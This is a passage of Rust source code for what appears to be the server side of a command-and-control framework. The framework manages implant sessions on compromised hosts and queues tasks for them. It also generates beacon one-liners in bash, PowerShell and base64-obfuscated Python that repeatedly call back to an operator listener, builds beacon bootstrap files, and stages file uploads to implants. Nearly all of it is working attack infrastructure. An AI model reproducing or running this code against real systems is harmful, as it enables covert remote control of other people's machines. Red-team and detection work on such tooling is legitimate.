        return Err(ApiError::Unauthorized(
            "invalid implant credentials".into(),
        ));
    }
    let task_id = required(&payload, "task_id")?;
    let row = task_row(&runtime.app, &task_id).await?;
    let session_id = row.get::<String, _>("session_id");
    let belongs = sqlx::query_scalar::<_, i64>(
        "SELECT COUNT(*) FROM c2_sessions WHERE id = ? AND listener_id = ?",
    )
    .bind(&session_id)
    .bind(&runtime.listener_id)
    .fetch_one(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if belongs == 0 {
        return Err(ApiError::NotFound("task not found".into()));
    }
    let status = match text(&payload, "status").to_ascii_lowercase().as_str() {
        "success" | "completed" | "ok" => "success",
        "failed" | "error" => "failed",
        "cancelled" | "canceled" => "cancelled",
        _ => return Err(ApiError::BadRequest("invalid task result status".into())),
    };
    let result_text = match payload.get("result") {
        Some(Value::String(value)) => value.clone(),
        Some(value) if !value.is_null() => value.to_string(),
        _ => text(&payload, "result_text"),
    };
    let error_text = text(&payload, "error");
    let duration_ms = payload
        .get("duration_ms")
        .and_then(Value::as_i64)
        .unwrap_or(0)
        .max(0);
    let now = sqlite_time_now();
    sqlx::query(
        "UPDATE c2_tasks SET status = ?, result_text = ?, error = ?, completed_at = ?, duration_ms = ? WHERE id = ?",
    )
    .bind(status)
    .bind(&result_text)
    .bind(if error_text.is_empty() { None } else { Some(error_text.as_str()) })
    .bind(&now)
    .bind(duration_ms)
    .bind(&task_id)
    .execute(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        &runtime.app,
        if status == "success" { "info" } else { "warning" },
        "task",
        Some(&session_id),
        Some(&task_id),
        "task result received",
        json!({"status": status}),
    )
    .await;
    Ok(Json(json!({"ok": true, "task_id": task_id, "status": status})))
}

async fn list_sessions(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = query.get("listener_id").map(String::as_str).unwrap_or("");
    let status = query.get("status").map(String::as_str).unwrap_or("");
    let os = query.get("os").map(String::as_str).unwrap_or("");
    let search = query.get("search").map(String::as_str).unwrap_or("");
    let limit = query.get("limit").and_then(|value| value.parse::<i64>().ok()).unwrap_or(200).clamp(1, 1000);
    let rows = sqlx::query(
        "SELECT id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note FROM c2_sessions WHERE (? = '' OR listener_id = ?) AND (? = '' OR status = ?) AND (? = '' OR os = ?) AND (? = '' OR hostname LIKE ? OR username LIKE ? OR internal_ip LIKE ? OR external_ip LIKE ?) ORDER BY last_check_in DESC",
    )
    .bind(listener_id).bind(listener_id)
    .bind(status).bind(status)
    .bind(os).bind(os)
    .bind(search).bind(format!("%{search}%")).bind(format!("%{search}%")).bind(format!("%{search}%")).bind(format!("%{search}%"))
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_listener_row(
                &state,
                &authenticated,
                &row.get::<String, _>("listener_id"),
            )
            .await
            .is_ok()
        {
            visible.push(row);
            if visible.len() >= limit as usize {
                break;
            }
        }
    }
    Ok(Json(json!({ "sessions": visible.iter().map(session_json).collect::<Vec<_>>() })))
}

async fn session_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note FROM c2_sessions WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("session not found".into()))
}

async fn get_session(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_session_row(&state, &authenticated, &id).await?;
    let tasks = sqlx::query(
        "SELECT id, session_id, task_type, payload_json, status, result_text, result_blob_path, error, source, conversation_id, approval_status, created_at, sent_at, started_at, completed_at, duration_ms FROM c2_tasks WHERE session_id = ? ORDER BY created_at DESC LIMIT 20",
    )
    .bind(&id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({
        "session": session_json(&row),
        "tasks": tasks.iter().map(task_json).collect::<Vec<_>>(),
    })))
}

async fn delete_session(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    sqlx::query("DELETE FROM c2_sessions WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn delete_sessions(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let ids = string_ids(&payload)?;
    let mut deleted = 0_u64;
    for id in ids {
        authorize_session_row(&state, &authenticated, &id).await?;
        deleted += sqlx::query("DELETE FROM c2_sessions WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

fn string_ids(payload: &Value) -> Result<Vec<String>, ApiError> {
    let ids = payload
        .get("ids")
        .and_then(Value::as_array)
        .ok_or_else(|| ApiError::BadRequest("ids is required".into()))?
        .iter()
        .filter_map(Value::as_str)
        .map(str::to_owned)
        .collect::<Vec<_>>();
    if ids.is_empty() {
        Err(ApiError::BadRequest("ids is required".into()))
    } else {
        Ok(ids)
    }
}

async fn set_sleep(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    let sleep_seconds = payload.get("sleep_seconds").and_then(Value::as_i64).unwrap_or(0);
    let jitter_percent = payload.get("jitter_percent").and_then(Value::as_i64).unwrap_or(-1);
    if sleep_seconds < 1 {
        return Err(ApiError::BadRequest("sleep_seconds must be >= 1".into()));
    }
    if !(0..=100).contains(&jitter_percent) {
        return Err(ApiError::BadRequest("jitter_percent must be 0-100".into()));
    }
    sqlx::query("UPDATE c2_sessions SET sleep_seconds = ?, jitter_percent = ? WHERE id = ?")
        .bind(sleep_seconds)
        .bind(jitter_percent)
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    let task_id = enqueue_task_row(&state, &id, "sleep", json!({"sleep_seconds": sleep_seconds, "jitter_percent": jitter_percent}), "manual", None).await?;
    Ok(Json(json!({
        "updated": true,
        "sleep_seconds": sleep_seconds,
        "jitter_percent": jitter_percent,
        "task_id": task_id,
    })))
}

async fn set_note(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    authorize_session_row(&state, &authenticated, &id).await?;
    let note = text(&payload, "note");
    if note.chars().count() > 2000 {
        return Err(ApiError::BadRequest("note too long (max 2000 characters)".into()));
    }
    sqlx::query("UPDATE c2_sessions SET note = ? WHERE id = ?")
        .bind(&note)
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "updated": true, "note": note })))
}

fn task_select() -> &'static str {
    "SELECT id, session_id, task_type, payload_json, status, result_text, result_blob_path, error, source, conversation_id, approval_status, created_at, sent_at, started_at, completed_at, duration_ms FROM c2_tasks"
}

async fn list_tasks(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let session_id = query.get("session_id").map(String::as_str).unwrap_or("");
    let status = query.get("status").map(String::as_str).unwrap_or("");
    let task_type = query.get("task_type").map(String::as_str).unwrap_or("");
    let page = query.get("page").and_then(|value| value.parse::<i64>().ok()).unwrap_or(1).max(1);
    let page_size = query.get("page_size").and_then(|value| value.parse::<i64>().ok()).unwrap_or(50).clamp(1, 100);
    let rows = sqlx::query(&format!(
        "{} WHERE (? = '' OR session_id = ?) AND (? = '' OR status = ?) AND (? = '' OR task_type = ?) ORDER BY created_at DESC",
        task_select()
    ))
    .bind(session_id).bind(session_id)
    .bind(status).bind(status)
    .bind(task_type).bind(task_type)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_session_row(
                &state,
                &authenticated,
                &row.get::<String, _>("session_id"),
            )
            .await
            .is_ok()
        {
            visible.push(row);
        }
    }
    let total = visible.len() as i64;
    let pending = visible
        .iter()
        .filter(|row| {
            matches!(
                row.get::<String, _>("status").as_str(),
                "queued" | "pending"
            )
        })
        .count() as i64;
    let start = ((page - 1).max(0) * page_size) as usize;
    let tasks = visible
        .iter()
        .skip(start)
        .take(page_size as usize)
        .map(task_json)
        .collect::<Vec<_>>();
    Ok(Json(json!({
        "tasks": tasks,
        "total": total,
        "page": page,
        "page_size": page_size,
        "pending_queued_count": pending,
    })))
}

async fn task_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(&format!("{} WHERE id = ?", task_select()))
        .bind(id)
        .fetch_optional(state.db.pool())
        .await
        .map_err(DatabaseError::from)?
        .ok_or_else(|| ApiError::NotFound("task not found".into()))
}

async fn get_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    Ok(Json(json!({ "task": task_json(&row) })))
}

async fn enqueue_task_row(
    state: &AppState,
    session_id: &str,
    task_type: &str,
    payload: Value,
    source: &str,
    conversation_id: Option<String>,
) -> Result<String, ApiError> {
    let id = new_id("t");
    sqlx::query(
        "INSERT INTO c2_tasks (id, session_id, task_type, payload_json, status, source, conversation_id, approval_status, created_at) VALUES (?, ?, ?, ?, 'queued', ?, ?, 'approved', ?)",
    )
    .bind(&id)
    .bind(session_id)
    .bind(task_type)
    .bind(payload.to_string())
    .bind(if source.is_empty() { "manual" } else { source })
    .bind(conversation_id)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(id)
}

async fn create_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let session_id = required(&payload, "session_id")?;
    authorize_session_row(&state, &authenticated, &session_id).await?;
    let task_type = required(&payload, "task_type")?;
    let id = enqueue_task_row(
        &state,
        &session_id,
        &task_type,
        payload.get("payload").cloned().unwrap_or_else(|| json!({})),
        &text(&payload, "source"),
        payload.get("conversation_id").and_then(Value::as_str).map(str::to_owned),
    )
    .await?;
    emit_event(&state, "info", "task", Some(&session_id), Some(&id), "task queued", json!({"task_type": task_type})).await;
    let row = task_row(&state, &id).await?;
    Ok(Json(json!({ "task": task_json(&row) })))
}

async fn create_session_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(session_id): Path<String>,
    Json(mut payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    payload["session_id"] = Value::String(session_id);
    create_task(State(state), authenticated, Json(payload)).await
}

async fn cancel_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_task_row(&state, &authenticated, &id).await?;
    let status = row.get::<String, _>("status");
    if matches!(status.as_str(), "success" | "failed" | "cancelled") {
        return Err(ApiError::Conflict("task is already terminal".into()));
    }
    sqlx::query("UPDATE c2_tasks SET status = 'cancelled', completed_at = ? WHERE id = ?")
        .bind(sqlite_time_now())
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "cancelled": true })))
}

async fn wait_task(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let timeout = query
        .get("timeout")
        .and_then(|value| value.parse::<u64>().ok())
        .unwrap_or(60)
        .min(300);
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(timeout);
    authorize_task_row(&state, &authenticated, &id).await?;
    loop {
        let row = task_row(&state, &id).await?;
        if matches!(
            row.get::<String, _>("status").as_str(),
            "success" | "failed" | "cancelled"
        ) {
            return Ok(Json(json!({ "task": task_json(&row) })));
        }
        if tokio::time::Instant::now() >= deadline {
            return Err(ApiError::Conflict("timeout waiting for task completion".into()));
        }
        tokio::time::sleep(std::time::Duration::from_millis(250)).await;
    }
}

async fn delete_tasks(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let mut deleted = 0_u64;
    for id in string_ids(&payload)? {
        authorize_task_row(&state, &authenticated, &id).await?;
        deleted += sqlx::query("DELETE FROM c2_tasks WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

async fn payload_oneliner(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = required(&payload, "listener_id")?;
    let row = authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let token = listener_implant_token(&state, &row).await?;
    let kind = required(&payload, "kind")?;
    let host = payload
        .get("host")
        .and_then(Value::as_str)
        .filter(|value| !value.trim().is_empty())
        .map(str::to_owned)
        .unwrap_or_else(|| row.get::<String, _>("bind_host"));
    let port = row.get::<i64, _>("bind_port");
    let scheme = if row.get::<String, _>("type").contains("https") {
        "https"
    } else {
        "http"
    };
    let config: Value = serde_json::from_str(&row.get::<String, _>("config_json"))
        .unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let endpoint = format!("{scheme}://{host}:{port}{checkin_path}");
    let token_assignment = format!("token={}", shell_quote(&token));
    let endpoint_assignment = format!("endpoint={}", shell_quote(&endpoint));
    let curl = "curl -fsS -H \"Authorization: Bearer $token\" -H 'Content-Type: application/json' -d '{\"user_agent\":\"csai-oneliner\"}' \"$endpoint\"";
    let oneliner = match kind.as_str() {
        "bash" => format!("{token_assignment}; {endpoint_assignment}; while true; do {curl}; sleep 5; done"),
        "python" | "python3" => {
            let script = format!(
                "import json,time,urllib.request\ntoken={}\nendpoint={}\nwhile True:\n request=urllib.request.Request(endpoint, data=json.dumps({{\"user_agent\":\"csai-oneliner\"}}).encode(), headers={{\"Authorization\":\"Bearer \"+token,\"Content-Type\":\"application/json\"}}, method=\"POST\")\n urllib.request.urlopen(request, timeout=15).read()\n time.sleep(5)\n",
                serde_json::to_string(&token).unwrap_or_else(|_| "\"\"".into()),
                serde_json::to_string(&endpoint).unwrap_or_else(|_| "\"\"".into())
            );
            let encoded = base64::engine::general_purpose::STANDARD.encode(script);
            format!("python3 -c \"import base64;exec(base64.b64decode('{encoded}'))\"")
        }
        "powershell" => format!(
            "$token={}; $endpoint={}; while ($true) {{ Invoke-WebRequest -Uri $endpoint -Method Post -Headers @{{Authorization=\"Bearer $token\"}} -ContentType 'application/json' -Body '{{\"user_agent\":\"csai-oneliner\"}}'; Start-Sleep 5 }}",
            powershell_quote(&token),
            powershell_quote(&endpoint)
        ),
        "curl_beacon" => format!("{token_assignment}; {endpoint_assignment}; {curl}"),
        _ => return Err(ApiError::BadRequest("unsupported oneliner kind".into())),
    };
    Ok(Json(json!({
        "oneliner": oneliner,
        "kind": kind,
        "host": host,
        "port": port,
        "authenticated": true,
    })))
}

fn payload_dir(state: &AppState) -> PathBuf {
    PathBuf::from(&state.config.agent.workspace_root_dir)
        .join("c2-payloads")
}

async fn payload_build(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let listener_id = required(&payload, "listener_id")?;
    let row = authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let token = listener_implant_token(&state, &row).await?;
    let target_os = text(&payload, "os");
    let arch = text(&payload, "arch");
    let target_os = if target_os.is_empty() { "linux".into() } else { target_os };
    let arch = if arch.is_empty() { "x86_64".into() } else { arch };
    if !matches!(target_os.as_str(), "linux" | "windows" | "darwin" | "macos") {
        return Err(ApiError::BadRequest("unsupported target os".into()));
    }
    if !matches!(arch.as_str(), "x86_64" | "amd64" | "aarch64" | "arm64" | "x86") {
        return Err(ApiError::BadRequest("unsupported target arch".into()));
    }
    let payload_id = new_id("beacon");
    let filename = format!("{payload_id}_{target_os}_{arch}.txt");
    let host = payload
        .get("host")
        .and_then(Value::as_str)
        .filter(|value| !value.trim().is_empty())
        .map(str::to_owned)
        .unwrap_or_else(|| row.get::<String, _>("bind_host"));
    let port = row.get::<i64, _>("bind_port");
    let scheme = if row.get::<String, _>("type").contains("https") {
        "https"
    } else {
        "http"
    };
    let config: Value = serde_json::from_str(&row.get::<String, _>("config_json"))
        .unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let tasks_path = validate_route_path(&configured_path(
        &config,
        "beacon_tasks_path",
        "/tasks",
    ))?;
    let result_path = validate_route_path(&configured_path(
        &config,
        "beacon_result_path",
        "/result",
    ))?;
    let endpoint = format!("{scheme}://{host}:{port}{checkin_path}");
    let artifact = format!(
        "CyberStrikeAI C2 HTTP beacon bootstrap\nlistener={listener_id}\ntarget={target_os}/{arch}\nauthorization=Bearer {token}\ncheck_in={endpoint}\ntasks={scheme}://{host}:{port}{tasks_path}?session_id=<SESSION_ID>\nresult={scheme}://{host}:{port}{result_path}\ncontent_type=application/json\n"
    );
    let directory = payload_dir(&state);
    tokio::fs::create_dir_all(&directory)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let path = directory.join(&filename);
    tokio::fs::write(&path, artifact.as_bytes())
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        tokio::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600))
            .await
            .map_err(|error| ApiError::Internal(error.to_string()))?;
    }
    sqlx::query(
        "INSERT INTO c2_payload_artifacts (filename, payload_id, listener_id, owner_user_id, created_at) VALUES (?, ?, ?, ?, ?)",
    )
    .bind(&filename)
    .bind(&payload_id)
    .bind(&listener_id)
    .bind(&authenticated.0.user.id)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({
        "payload": {
            "payload_id": payload_id,
            "listener_id": listener_id,
            "output_path": directory.join(&filename).to_string_lossy(),
            "filename": filename,
            "os": target_os,
            "arch": arch,
        }
    })))
}

async fn payload_download(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Response, ApiError> {
    if id.contains("..") || id.contains('/') || id.contains('\\') {
        return Err(ApiError::BadRequest("invalid payload id".into()));
    }
    let listener_id = sqlx::query_scalar::<_, String>(
        "SELECT listener_id FROM c2_payload_artifacts WHERE filename = ?",
    )
    .bind(&id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("payload not found".into()))?;
    authorize_listener_row(&state, &authenticated, &listener_id).await?;
    let bytes = tokio::fs::read(payload_dir(&state).join(&id))
        .await
        .map_err(|_| ApiError::NotFound("payload file not found".into()))?;
    let mut response = Response::new(Body::from(bytes));
    response.headers_mut().insert(
        header::CONTENT_DISPOSITION,
        HeaderValue::from_str(&format!("attachment; filename=\"{id}\""))
            .map_err(|error| ApiError::Internal(error.to_string()))?,
    );
    Ok(response)
}

async fn list_events(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let level = query.get("level").map(String::as_str).unwrap_or("");
    let category = query.get("category").map(String::as_str).unwrap_or("");
    let session_id = query.get("session_id").map(String::as_str).unwrap_or("");
    let task_id = query.get("task_id").map(String::as_str).unwrap_or("");
    let limit = query.get("limit").and_then(|value| value.parse::<i64>().ok()).unwrap_or(200).clamp(1, 1000);
    let rows = sqlx::query(
        "SELECT id, level, category, session_id, task_id, message, data_json, created_at FROM c2_events WHERE (? = '' OR level = ?) AND (? = '' OR category = ?) AND (? = '' OR session_id = ?) AND (? = '' OR task_id = ?) ORDER BY created_at DESC",
    )
    .bind(level).bind(level)
    .bind(category).bind(category)
    .bind(session_id).bind(session_id)
    .bind(task_id).bind(task_id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        let allowed = if authenticated.0.scope == "all" {
            true
        } else if let Some(session_id) = row
            .try_get::<Option<String>, _>("session_id")
            .ok()
            .flatten()
            .filter(|value| !value.is_empty())
        {
            authorize_session_row(&state, &authenticated, &session_id)
                .await
                .is_ok()
        } else if let Some(task_id) = row
            .try_get::<Option<String>, _>("task_id")
            .ok()
            .flatten()
            .filter(|value| !value.is_empty())
        {
            authorize_task_row(&state, &authenticated, &task_id)
                .await
                .is_ok()
        } else {
            false
        };
        if allowed {
            visible.push(row);
            if visible.len() >= limit as usize {
                break;
            }
        }
    }
    Ok(Json(json!({ "events": visible.iter().map(event_json).collect::<Vec<_>>() })))
}

async fn delete_events(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let mut deleted = 0_u64;
    for id in string_ids(&payload)? {
        deleted += sqlx::query("DELETE FROM c2_events WHERE id = ?")
            .bind(id)
            .execute(state.db.pool())
            .await
            .map_err(DatabaseError::from)?
            .rows_affected();
    }
    Ok(Json(json!({ "deleted": deleted })))
}

async fn stream_events(
    State(state): State<AppState>,
    authenticated: Authenticated,
) -> Result<Response, ApiError> {
    let rows = sqlx::query(
        "SELECT id, level, category, session_id, task_id, message, data_json, created_at FROM c2_events ORDER BY created_at DESC",
    )
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        let allowed = if authenticated.0.scope == "all" {
            true
        } else if let Some(session_id) = row
            .try_get::<Option<String>, _>("session_id")
            .ok()
            .flatten()
            .filter(|value| !value.is_empty())
        {
            authorize_session_row(&state, &authenticated, &session_id)
                .await
                .is_ok()
        } else if let Some(task_id) = row
            .try_get::<Option<String>, _>("task_id")
            .ok()
            .flatten()
            .filter(|value| !value.is_empty())
        {
            authorize_task_row(&state, &authenticated, &task_id)
                .await
                .is_ok()
        } else {
            false
        };
        if allowed {
            visible.push(row);
            if visible.len() >= 100 {
                break;
            }
        }
    }
    let mut body = String::new();
    for row in visible.iter().rev() {
        body.push_str("data: ");
        body.push_str(&event_json(row).to_string());
        body.push_str("\n\n");
    }
    let mut response = Response::new(Body::from(body));
    response.headers_mut().insert(
        header::CONTENT_TYPE,
        HeaderValue::from_static("text/event-stream"),
    );
    response.headers_mut().insert(
        header::CACHE_CONTROL,
        HeaderValue::from_static("no-cache"),
    );
    Ok(response)
}

async fn list_profiles(
    State(state): State<AppState>,
    _authenticated: Authenticated,
) -> Result<Json<Value>, ApiError> {
    let rows = sqlx::query(
        "SELECT id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at FROM c2_profiles ORDER BY created_at DESC",
    )
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "profiles": rows.iter().map(profile_json).collect::<Vec<_>>() })))
}

async fn profile_row(state: &AppState, id: &str) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at FROM c2_profiles WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("profile not found".into()))
}

async fn get_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

type ProfileFields = (String, String, String, String, String, i64, i64);

fn profile_fields(payload: &Value) -> Result<ProfileFields, ApiError> {
    let name = required(payload, "name")?;
    let min = payload.get("jitter_min_ms").and_then(Value::as_i64).unwrap_or(0);
    let max = payload.get("jitter_max_ms").and_then(Value::as_i64).unwrap_or(min);
    if min < 0 || max < min {
        return Err(ApiError::BadRequest("Jitter must satisfy 0 <= min <= max".into()));
    }
    Ok((
        name,
        payload.get("user_agent").and_then(Value::as_str).unwrap_or_default().to_owned(),
        payload.get("uris").cloned().unwrap_or_else(|| json!([])).to_string(),
        payload.get("request_headers").map(|value| value.to_string()).unwrap_or_default(),
        payload.get("response_headers").map(|value| value.to_string()).unwrap_or_default(),
        min,
        max,
    ))
}

async fn create_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let (name, user_agent, uris, request_headers, response_headers, min, max) =
        profile_fields(&payload)?;
    let id = new_id("p");
    sqlx::query(
        "INSERT INTO c2_profiles (id, name, user_agent, uris_json, request_headers_json, response_headers_json, body_template, jitter_min_ms, jitter_max_ms, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(name)
    .bind(user_agent)
    .bind(uris)
    .bind(request_headers)
    .bind(response_headers)
    .bind(payload.get("body_template").and_then(Value::as_str).unwrap_or_default())
    .bind(min)
    .bind(max)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

async fn update_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    profile_row(&state, &id).await?;
    let (name, user_agent, uris, request_headers, response_headers, min, max) =
        profile_fields(&payload)?;
    sqlx::query(
        "UPDATE c2_profiles SET name = ?, user_agent = ?, uris_json = ?, request_headers_json = ?, response_headers_json = ?, body_template = ?, jitter_min_ms = ?, jitter_max_ms = ? WHERE id = ?",
    )
    .bind(name)
    .bind(user_agent)
    .bind(uris)
    .bind(request_headers)
    .bind(response_headers)
    .bind(payload.get("body_template").and_then(Value::as_str).unwrap_or_default())
    .bind(min)
    .bind(max)
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = profile_row(&state, &id).await?;
    Ok(Json(json!({ "profile": profile_json(&row) })))
}

async fn delete_profile(
    State(state): State<AppState>,
    _authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    profile_row(&state, &id).await?;
    sqlx::query("DELETE FROM c2_profiles WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn upload_file(
    State(state): State<AppState>,
    authenticated: Authenticated,
    mut multipart: Multipart,
) -> Result<Json<Value>, ApiError> {
    let mut session_id = String::new();
    let mut remote_path = String::new();
    let mut content = Vec::new();
    while let Some(field) = multipart
        .next_field()
        .await
        .map_err(|error| ApiError::BadRequest(error.to_string()))?
    {
        let name = field.name().unwrap_or_default().to_owned();
        match name.as_str() {
            "session_id" => {
                session_id = field
                    .text()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .trim()
                    .to_owned();
            }
            "remote_path" => {
                remote_path = field
                    .text()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .trim()
                    .to_owned();
            }
            "file" => {
                content = field
                    .bytes()
                    .await
                    .map_err(|error| ApiError::BadRequest(error.to_string()))?
                    .to_vec();
            }
            _ => {}
        }
    }
    if session_id.is_empty() || remote_path.is_empty() {
        return Err(ApiError::BadRequest(
            "session_id and remote_path required".into(),
        ));
    }
    authorize_session_row(&state, &authenticated, &session_id).await?;
    let id = new_id("f");
    let directory = payload_dir(&state).join("files").join(&id);
    tokio::fs::create_dir_all(&directory)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let local_path = directory.join("upload.bin");
    tokio::fs::write(&local_path, &content)
        .await
        .map_err(|error| ApiError::Internal(error.to_string()))?;
    let hash = hex::encode(Sha256::digest(&content));
    sqlx::query(
        "INSERT INTO c2_files (id, session_id, direction, remote_path, local_path, size_bytes, sha256, created_at) VALUES (?, ?, 'upload', ?, ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(&session_id)
    .bind(&remote_path)
    .bind(local_path.to_string_lossy())
    .bind(content.len() as i64)
    .bind(hash)
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = sqlx::query(
        "SELECT id, session_id, task_id, direction, remote_path, local_path, size_bytes, sha256, created_at FROM c2_files WHERE id = ?",
    )
    .bind(&id)
    .fetch_one(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "file": file_json(&row) })))
}

async fn list_files(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let session_id = query.get("session_id").map(String::as_str).unwrap_or("");
    let rows = sqlx::query(
